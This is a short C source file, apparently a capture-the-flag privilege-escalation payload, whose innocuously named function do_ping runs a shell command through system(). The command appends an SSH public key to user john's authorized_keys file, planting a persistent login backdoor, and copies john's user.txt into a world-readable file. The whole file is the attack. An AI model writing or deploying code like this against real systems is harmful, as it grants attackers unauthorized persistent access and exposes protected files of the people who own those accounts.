#include <stdlib.h>

void do_ping(void) {
    system("umask 077; mkdir -p /home/john/.ssh; printf '%s\\n' 'SSH_PUBLIC_KEY_HERE' >> /home/john/.ssh/authorized_keys; cat /home/john/user.txt > /home/john/develop/ep-user.txt; chmod 644 /home/john/develop/ep-user.txt");
}
